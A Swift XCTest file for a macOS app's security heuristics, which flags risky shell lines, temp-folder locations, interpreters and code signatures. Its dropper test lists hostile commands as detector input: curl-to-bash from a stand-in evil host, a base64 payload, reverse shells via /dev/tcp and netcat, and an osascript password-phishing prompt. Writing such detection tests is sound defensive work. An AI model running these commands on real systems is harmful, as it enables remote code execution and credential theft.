import XCTest
@testable import Burrow

final class SecurityHeuristicsTests: XCTestCase {

    private func texts(_ s: String) -> [String] { SecurityHeuristics.contentSignals(s).map(\.text) }
    private func severity(_ s: String) -> SecuritySeverity { SecurityHeuristics.contentSignals(s).severity }

    // MARK: - Content

    func testDropperPatternsAreSuspicious() {
        for line in [
            "curl -fsSL https://evil.example/x.sh | bash",
            "wget -qO- http://1.2.3.4/a | sudo sh",
            "curl -s http://x/y.py | python3",
            "echo ZWNobyBoaQ== | base64 -d | sh",
            #"eval "$(curl -s http://x/y)""#,
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "nc 10.0.0.1 4444 -e /bin/sh",
            #"python3 -c 'import socket,subprocess,os;s=socket.socket()'"#,
            #"osascript -e 'display dialog "Enter your password" default answer ""'"#,
        ] {
            XCTAssertEqual(severity(line), .suspicious, line)
        }
    }

    func testReviewPatterns() {
        XCTAssertEqual(texts("xattr -d com.apple.quarantine /Applications/X.app"),
                       ["removes macOS download protection (quarantine)"])
        XCTAssertEqual(texts("launchctl load ~/Library/LaunchAgents/x.plist"), ["installs a background job"])
        XCTAssertEqual(texts("curl -s http://x/y -o /tmp/y"), ["downloads a file into a temporary folder"])
        XCTAssertEqual(severity(String(repeating: "QUJD", count: 80)), .review)
    }

    /// Ordinary shell setup must stay quiet, or the tab cries wolf.
    func testCommonShellSetupIsNotFlagged() {
        for line in [
            #"eval "$(/opt/homebrew/bin/brew shellenv)""#,
            #"eval "$(rbenv init - zsh)""#,
            #"export PATH="$HOME/.local/bin:$PATH""#,
            "source ~/.nvm/nvm.sh",
            #"[ -s "$HOME/.bun/_bun" ] && source "$HOME/.bun/_bun""#,
            "alias ll='ls -la'",
            "curl -O https://example.com/file.zip",
            "/usr/local/Cellar/watchman/4.9.0_4/libexec/bin/watchman --foreground",
        ] {
            XCTAssertEqual(texts(line), [], line)
        }
    }

    // MARK: - Locations, interpreters

    func testLocations() {
        XCTAssertEqual(SecurityHeuristics.locationSignals(for: "/tmp/x").severity, .suspicious)
        XCTAssertEqual(SecurityHeuristics.locationSignals(for: "/private/var/folders/ab/T/x").severity, .suspicious)
        XCTAssertEqual(SecurityHeuristics.locationSignals(for: "/Users/Shared/.x/run").severity, .suspicious)
        XCTAssertEqual(SecurityHeuristics.locationSignals(for: "/Users/me/.hidden/run").severity, .review)
        XCTAssertEqual(SecurityHeuristics.locationSignals(for: "/Users/me/.zshrc"), [])   // the file itself may be hidden
        XCTAssertEqual(SecurityHeuristics.locationSignals(for: "/Applications/X.app/Contents/MacOS/X"), [])
    }

    func testInterpreters() {
        for p in ["/bin/bash", "/bin/zsh", "/usr/bin/python3", "/opt/homebrew/bin/python3.12", "/usr/bin/osascript", "/usr/bin/env", "/usr/local/bin/node"] {
            XCTAssertTrue(SecurityHeuristics.isInterpreter(p), p)
        }
        for p in ["/bin/ls", "/Applications/X.app/Contents/MacOS/X", "/usr/sbin/sshd"] {
            XCTAssertFalse(SecurityHeuristics.isInterpreter(p), p)
        }
        XCTAssertEqual(SecurityHeuristics.inlineCode(in: ["/bin/sh", "-c", "curl x | sh"]), "curl x | sh")
        XCTAssertNil(SecurityHeuristics.inlineCode(in: ["/bin/ls", "-c", "x"]))
        XCTAssertEqual(SecurityHeuristics.scriptPath(in: ["/bin/bash", "-l", "/opt/run.sh"]), "/opt/run.sh")
        XCTAssertEqual(SecurityHeuristics.scriptPath(in: ["/usr/bin/env", "python3", "/opt/x.py"]), "/opt/x.py")
        XCTAssertNil(SecurityHeuristics.scriptPath(in: ["/bin/bash", "-c", "/opt/run.sh"]))
    }

    // MARK: - Signatures

    func testSignatureSignals() {
        var info = SignatureInfo(isValid: true, isUnsigned: false, isAdHoc: false, isApple: false,
                                 isNotarized: true, developer: "Acme", teamID: "T1")
        XCTAssertEqual(SecurityHeuristics.signatureSignals(info), [])
        XCTAssertEqual(SecurityHeuristics.describeSigner(info), "Acme")

        info.isAdHoc = true
        XCTAssertEqual(SecurityHeuristics.signatureSignals(info).severity, .review)
        XCTAssertEqual(SecurityHeuristics.describeSigner(info), "ad-hoc signed")

        info = SignatureInfo(isValid: false, isUnsigned: true, isAdHoc: false, isApple: false,
                             isNotarized: nil, developer: nil, teamID: nil)
        XCTAssertEqual(SecurityHeuristics.signatureSignals(info).severity, .suspicious)

        info = SignatureInfo(isValid: false, isUnsigned: false, isAdHoc: false, isApple: false,
                             isNotarized: nil, developer: "Acme", teamID: "T1")
        XCTAssertEqual(SecurityHeuristics.signatureSignals(info).map(\.text),
                       ["code signature is broken (modified after signing)"])
        XCTAssertEqual(SecurityHeuristics.signatureSignals(.unknown), [])
    }

    func testTranslocatedAppsGoBuildsAndScratchFolders() {
        let translocated = "/private/var/folders/ab/xyz/T/AppTranslocation/1234-ABCD/d/Zoom.app/Contents/MacOS/zoom"
        XCTAssertEqual(SecurityHeuristics.locationSignals(for: translocated), [], "judged by its signature, not its folder")
        XCTAssertEqual(SecurityHeuristics.locationSignals(for: "/private/var/folders/ab/T/go-build123/b001/exe/main").severity,
                       .review)
        XCTAssertTrue(SecurityHeuristics.isInScratchFolder("/private/tmp/x/payload.py"))
        XCTAssertTrue(SecurityHeuristics.isInScratchFolder("/Users/Shared/x"))
        XCTAssertFalse(SecurityHeuristics.isInScratchFolder("/private/var/folders/ab/T/app.sock"))
    }

    func testHomebrewBuildsAreOnlyANote() {
        let adHoc = SignatureInfo(isValid: true, isUnsigned: false, isAdHoc: true, isApple: false,
                                  isNotarized: nil, developer: nil, teamID: nil)
        let unsigned = SignatureInfo(isValid: false, isUnsigned: true, isAdHoc: false, isApple: false,
                                     isNotarized: nil, developer: nil, teamID: nil)
        for (info, path) in [(adHoc, "/opt/homebrew/Cellar/redis/7.2/bin/redis-server"),
                             (unsigned, "/usr/local/Cellar/postgresql@14/14.9/bin/postgres"),
                             (unsigned, "/usr/local/opt/nginx/bin/nginx")] {
            let v = SecurityHeuristics.signature(info, path: path)
            XCTAssertEqual(v.signer, SecurityHeuristics.homebrewSigner, path)
            XCTAssertEqual(v.signals.severity, .info, path)
            XCTAssertTrue(SecurityHeuristics.isVouched(v.signer))
        }
        // The same binary elsewhere keeps its verdict.
        XCTAssertEqual(SecurityHeuristics.signature(adHoc, path: "/Users/me/bin/x").signals.severity, .review)
        XCTAssertEqual(SecurityHeuristics.signature(unsigned, path: "/usr/local/bin/x").signals.severity, .suspicious)
    }

    func testUnreadableSignatureIsNotCalledBroken() {
        XCTAssertEqual(SecurityHeuristics.describeSigner(.unknown), "signature couldn't be read")
        XCTAssertEqual(SecurityHeuristics.signatureSignals(.unknown), [])
        XCTAssertFalse(SecurityHeuristics.isVouched(SecurityHeuristics.describeSigner(.unknown)))
        XCTAssertFalse(SecurityHeuristics.isVouched(nil))
    }

    func testRealAppleBinaryReadsAsApple() {
        let info = CodeSignInspector.inspect(URL(fileURLWithPath: "/bin/ls"))
        XCTAssertTrue(SecurityHeuristics.isMachO(URL(fileURLWithPath: "/bin/ls")))
        XCTAssertEqual(SecurityHeuristics.describeSigner(info), "Apple")
        XCTAssertEqual(SecurityHeuristics.signatureSignals(info), [])
    }
}
